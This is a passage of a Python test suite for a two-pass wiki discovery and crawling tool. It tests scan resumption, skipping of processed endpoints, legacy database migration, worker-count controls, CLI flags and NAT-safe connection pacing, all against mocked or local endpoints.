                        if p2 and p2["status"] in ("completed", "failed"):
                            break
            time.sleep(0.05)

        assert final_job is not None
        assert final_job["status"] == "completed"
        assert final_job["endpoints_probed"] == 4
        assert final_job["resume_cursor"] == 4
        assert final_job["wikis_confirmed"] == 2
        assert final_job["config"]["concurrency"] == 3
        assert final_job["config"]["pass2_concurrency"] == 4

        # Crucial invariant: resumed run ONLY probed cancelled #2 & unstarted #3 — NEVER #0 or #1!
        resumed_ports = [port for _ip, port in probe_log]
        assert usemod_port not in resumed_ports
        assert dead_port_1 not in resumed_ports
        assert set(resumed_ports) == {dead_port_2, mw_port}

        # Crucial invariant: auto_pass2 promoted BOTH pre-stop (usemod) AND post-resume (mediawiki) wikis!
        assert final_job["promoted_pass2_job_id"] is not None
        p2_jobs = client.get("/api/pass2/jobs").json()["jobs"]
        promoted_p2 = next(x for x in p2_jobs if x["id"] == final_job["promoted_pass2_job_id"])
        assert len(promoted_p2["wiki_target_ids"]) == 2

        # 3. Starting a brand-new scan with overlapping targets + dead_port_3 skips first 4 processed endpoints!
        probe_log.clear()
        r_rerun = client.post(
            "/api/pass1/scan",
            json={
                "name": "Overlapping Skip Scan",
                "ranges": targets + [f"127.0.0.1:{dead_port_3}"],
                "concurrency": 2,
                "connect_timeout_sec": 0.4,
                "read_timeout_sec": 1.0,
                "allow_private_ips": True,
                "auto_pass2": False,
                "skip_processed": True,
                "sync": True,
            },
        )
        assert r_rerun.status_code == 200
        rerun_json = r_rerun.json()
        assert rerun_json["endpoints_skipped"] == 4
        assert rerun_json["endpoints_probed"] == 1
        assert [port for _ip, port in probe_log] == [dead_port_3]

        # 4. Re-running with skip_processed=False probes all 5 endpoints again
        probe_log.clear()
        r_reprobe = client.post(
            "/api/pass1/scan",
            json={
                "name": "Reprobe All Scan",
                "ranges": targets + [f"127.0.0.1:{dead_port_3}"],
                "concurrency": 2,
                "connect_timeout_sec": 0.4,
                "read_timeout_sec": 1.0,
                "allow_private_ips": True,
                "auto_pass2": False,
                "skip_processed": False,
                "sync": True,
            },
        )
        assert r_reprobe.status_code == 200
        reprobe_json = r_reprobe.json()
        assert reprobe_json["endpoints_skipped"] == 0
        assert reprobe_json["endpoints_probed"] == 5
        assert len(probe_log) == 5

        # 5. DELETE /api/pass1/processed clears tracked endpoints completely
        r_del = client.delete("/api/pass1/processed")
        assert r_del.status_code == 200
        assert r_del.json()["cleared_count"] == 5
        assert r_del.json()["total_processed"] == 0

    # 6. CancelledError / KeyboardInterrupt safety saves checkpoint & processed endpoints directly
    with get_session() as s:
        async def _raise_interrupt(ep, client, config, **kwargs):
            raise KeyboardInterrupt("simulated Ctrl+C")

        monkeypatch.setattr(p1_scan, "_probe_single_endpoint", _raise_interrupt)
        with pytest.raises(KeyboardInterrupt):
            execute_pass1_scan(
                s,
                Pass1JobConfig(
                    name="Interrupted CLI Scan",
                    ranges=[f"127.0.0.1:{usemod_port}"],
                    concurrency=1,
                    allow_private_ips=True,
                    auto_pass2=False,
                    skip_processed=False,
                ),
            )
        latest = WikiSpiderRepository(s).list_pass1_jobs(limit=1)[0]
        assert latest.status == "stopped"
        assert latest.finished_at is not None
        assert latest.last_checkpoint_at is not None


def test_legacy_db_migration_startup_recovery_and_worker_selectors_ui_api_cli(
    isolated_wiki_db,
    mock_wiki_network: dict,
) -> None:
    """Verify legacy DB auto-migration, stale running-job recovery on startup, and Pass 1/Pass 2 worker controls."""
    import sqlite3

    db_path = Path(isolated_wiki_db.url.database)
    isolated_wiki_db.dispose()

    u_port = int(mock_wiki_network["usemod_port"])
    legacy_ports_json = json.dumps([u_port, u_port + 51, u_port + 52, u_port + 53, u_port + 54])

    # 1. Seed a legacy DB missing new checkpoint columns and processed-endpoint tables
    conn = sqlite3.connect(db_path)
    try:
        conn.executescript(
            f"""
            DROP TABLE IF EXISTS pass1_processed_ipv4_blocks;
            DROP TABLE IF EXISTS pass1_processed_endpoints;
            DROP TABLE IF EXISTS pass1_jobs;
            CREATE TABLE pass1_jobs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name VARCHAR(255) NOT NULL,
                status VARCHAR(32) NOT NULL DEFAULT 'queued',
                target_ranges_json JSON NOT NULL,
                ports_json JSON NOT NULL,
                config_json JSON NOT NULL,
                total_endpoints_planned INTEGER NOT NULL DEFAULT 0,
                endpoints_probed INTEGER NOT NULL DEFAULT 0,
                live_hosts_found INTEGER NOT NULL DEFAULT 0,
                wikis_confirmed INTEGER NOT NULL DEFAULT 0,
                auto_pass2 BOOLEAN NOT NULL DEFAULT 1,
                promoted_pass2_job_id INTEGER NULL,
                started_at DATETIME NULL,
                finished_at DATETIME NULL
            );
            INSERT INTO pass1_jobs (
                id, name, status, target_ranges_json, ports_json, config_json,
                total_endpoints_planned, endpoints_probed, auto_pass2
            ) VALUES (
                1, 'Interrupted Legacy Scan', 'running',
                '["127.0.0.1"]', '{legacy_ports_json}',
                '{{"concurrency": 2, "allow_private_ips": true}}',
                5, 3, 0
            );
            """
        )
        conn.commit()
    finally:
        conn.close()

    # Dispose cached engine so init_db() inspects & migrates the legacy DB cleanly
    init_db()
    inspector = sa_inspect(create_db_engine())
    p1_cols = {c["name"] for c in inspector.get_columns("pass1_jobs")}
    assert {"endpoints_skipped", "resume_cursor", "completed_ahead_json", "last_checkpoint_at"}.issubset(p1_cols)
    tables = set(inspector.get_table_names())
    assert {"pass1_processed_ipv4_blocks", "pass1_processed_endpoints"}.issubset(tables)

    # 2. FastAPI startup lifespan automatically marks orphaned 'running' jobs as 'stopped'
    app = create_app()
    with TestClient(app) as client:
        jobs = client.get("/api/pass1/jobs").json()["jobs"]
        assert jobs[0]["id"] == 1
        assert jobs[0]["status"] == "stopped"
        assert jobs[0]["endpoints_probed"] == 3

        # 3. Verify Pass 1 & Pass 2 worker selectors are exposed in Simple Mode + Detailed Mode HTML
        html = client.get("/").text
        for required_id in (
            "scanPass1Workers",
            "scanPass2Workers",
            "tablePass2Workers",
            "chkSkipProcessed",
            "chkNatSafeSyn",
            "pass1WorkerHint",
            "processedEndpointsBadge",
            "btnClearProcessedEndpoints",
            "pass1ResumeBar",
            "resumablePass1Select",
            "btnResumeSelectedPass1",
            "cfgPass1Concurrency",
            "cfgPass2Concurrency",
        ):
            assert f'id="{required_id}"' in html
        # btnResumeJob must no longer be hidden behind .detailed-only
        assert 'id="btnResumeJob"' in html
        resume_btn_line = next(line for line in html.splitlines() if 'id="btnResumeJob"' in line)
        assert "detailed-only" not in resume_btn_line
        assert 'id="cfgPass2Concurrency" value="16" min="1" max="512"' in html

        # 4. Multi-wiki Pass 2 execution with explicit pass2_workers > 64 (validates raised API cap)
        r_p1 = client.post(
            "/api/pass1/scan",
            json={
                "name": "Worker Test Pass 1",
                "ranges": [
                    f"127.0.0.1:{mock_wiki_network['usemod_port']}",
                    f"127.0.0.1:{mock_wiki_network['mediawiki_port']}",
                    f"127.0.0.1:{mock_wiki_network['dokuwiki_port']}",
                ],
                "pass1_workers": 3,
                "pass2_workers": 72,
                "allow_private_ips": True,
                "auto_pass2": False,
                "sync": True,
            },
        )
        assert r_p1.status_code == 200
        assert r_p1.json()["concurrency"] == 3
        assert r_p1.json()["pass2_concurrency"] == 72

        wiki_ids = r_p1.json()["confirmed_wiki_ids"]
        assert len(wiki_ids) == 3

        r_p2 = client.post(
            "/api/pass2/crawl",
            json={
                "name": "High-Worker Multi-Wiki Pass 2",
                "wiki_target_ids": wiki_ids,
                "pass2_workers": 96,
                "max_pages_per_wiki": 6,
                "max_depth": 1,
                "sync": True,
            },
        )
        assert r_p2.status_code == 200
        p2_res = r_p2.json()
        assert p2_res["concurrency"] == 96
        assert p2_res["status"] == "completed"
        assert p2_res["wikis_crawled"] == 3
        assert p2_res["wikis_completed"] == 3
        assert p2_res["pages_crawled"] >= 3

        # 5. Legacy job #1 resumes cleanly with fallback seek (max(0, 3 - 2) = 1) when started synchronously
        r_legacy = client.post(
            "/api/pass1/scan",
            json={
                "resume_job_id": 1,
                "pass1_workers": 2,
                "pass2_workers": 4,
                "skip_processed": False,
                "sync": True,
            },
        )
        assert r_legacy.status_code == 200
        leg_json = r_legacy.json()
        assert leg_json["pass1_job_id"] == 1
        assert leg_json["status"] == "completed"
        assert leg_json["concurrency"] == 2
        assert leg_json["pass2_concurrency"] == 4

    # 6. CLI options smoke check (--pass1-workers, --pass2-workers, --workers, --resume, --skip-processed/--reprobe)
    runner = CliRunner()
    h_p1 = runner.invoke(cli_app, ["pass1", "--help"])
    assert h_p1.exit_code == 0
    for flag in ("--pass1-workers", "--skip-processed", "--reprobe", "--nat-safe", "--raw-syn", "--resume"):
        assert flag in h_p1.output

    h_p2 = runner.invoke(cli_app, ["pass2", "--help"])
    assert h_p2.exit_code == 0
    for flag in ("--pass2-workers", "--workers", "--concurrency"):
        assert flag in h_p2.output

    h_2p = runner.invoke(cli_app, ["two-pass", "--help"])
    assert h_2p.exit_code == 0
    for flag in ("--pass1-workers", "--pass2-workers", "--skip-processed", "--nat-safe", "--resume"):
        assert flag in h_2p.output

    res_status = runner.invoke(cli_app, ["status"])
    assert res_status.exit_code == 0
    assert "Tracked Processed IP:Ports" in res_status.output


def test_nat_safe_syn_pacing_and_congestion_warning(
    isolated_wiki_db,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify NAT-safe SYN pacing bounds concurrency and unthrottled congestion detection emits warnings."""
    import sentinal_wiki_spider.spider.pass1_scanner as p1_scan
    from sentinal_wiki_spider.spider.pass1_scanner import (
        Pass1JobConfig,
        _AsyncSynPacer,
        execute_pass1_scan,
    )

    init_db()

    # 1. _AsyncSynPacer enforces max_concurrent and smooth pacing interval
    async def _check_pacer() -> tuple[int, float]:
        pacer = _AsyncSynPacer(max_concurrent=3, max_rate_per_sec=100.0)
        in_flight = 0
        peak_in_flight = 0

        async def _slot_task() -> None:
            nonlocal in_flight, peak_in_flight
            async with pacer.slot():
                in_flight += 1
                peak_in_flight = max(peak_in_flight, in_flight)
                await asyncio.sleep(0.02)
                in_flight -= 1

        t0 = time.perf_counter()
        await asyncio.gather(*(_slot_task() for _ in range(8)))
        return peak_in_flight, time.perf_counter() - t0

    peak, elapsed = asyncio.run(_check_pacer())
    assert peak <= 3
    assert elapsed >= 0.05

    # 2. High-worker public scan with nat_safe_mode=True caps effective workers without hiding configured concurrency
    async def _fake_timeout_probe(ep, client, config, **kwargs):
        return {"_tcp_outcome": "timeout"}

    monkeypatch.setattr(p1_scan, "_probe_single_endpoint", _fake_timeout_probe)

    with get_session() as sess:
        res_safe = execute_pass1_scan(
            sess,
            Pass1JobConfig(
                name="NAT Safe High Workers",
                ranges=["8.8.0.0/29"],
                ports=[80],
                concurrency=4096,
                allow_private_ips=False,
                nat_safe_mode=True,
                auto_pass2=False,
                skip_processed=False,
            ),
        )
        assert res_safe["concurrency"] == 4096
        assert res_safe["nat_safe_mode"] is True
        assert res_safe["nat_safe_active"] is True
        assert res_safe["effective_workers"] <= 256

    # 3. Unthrottled public scan encountering >= 4096 timeouts with 0 live hosts emits pass1_congestion_warning
    events: list[dict] = []
    with get_session() as sess:
        res_warn = execute_pass1_scan(
            sess,
            Pass1JobConfig(
                name="Unthrottled Congestion Detection",
                ranges=["8.8.0.0/19"],
                ports=[80],
                max_hosts=4500,
                concurrency=512,
                allow_private_ips=False,
                nat_safe_mode=False,
                auto_pass2=False,
                skip_processed=False,
            ),
            event_callback=events.append,
        )
        assert res_warn["status"] == "completed"
        assert res_warn["nat_safe_active"] is False
        assert res_warn["effective_workers"] == 512
        assert any(ev.get("event") == "pass1_congestion_warning" for ev in events)







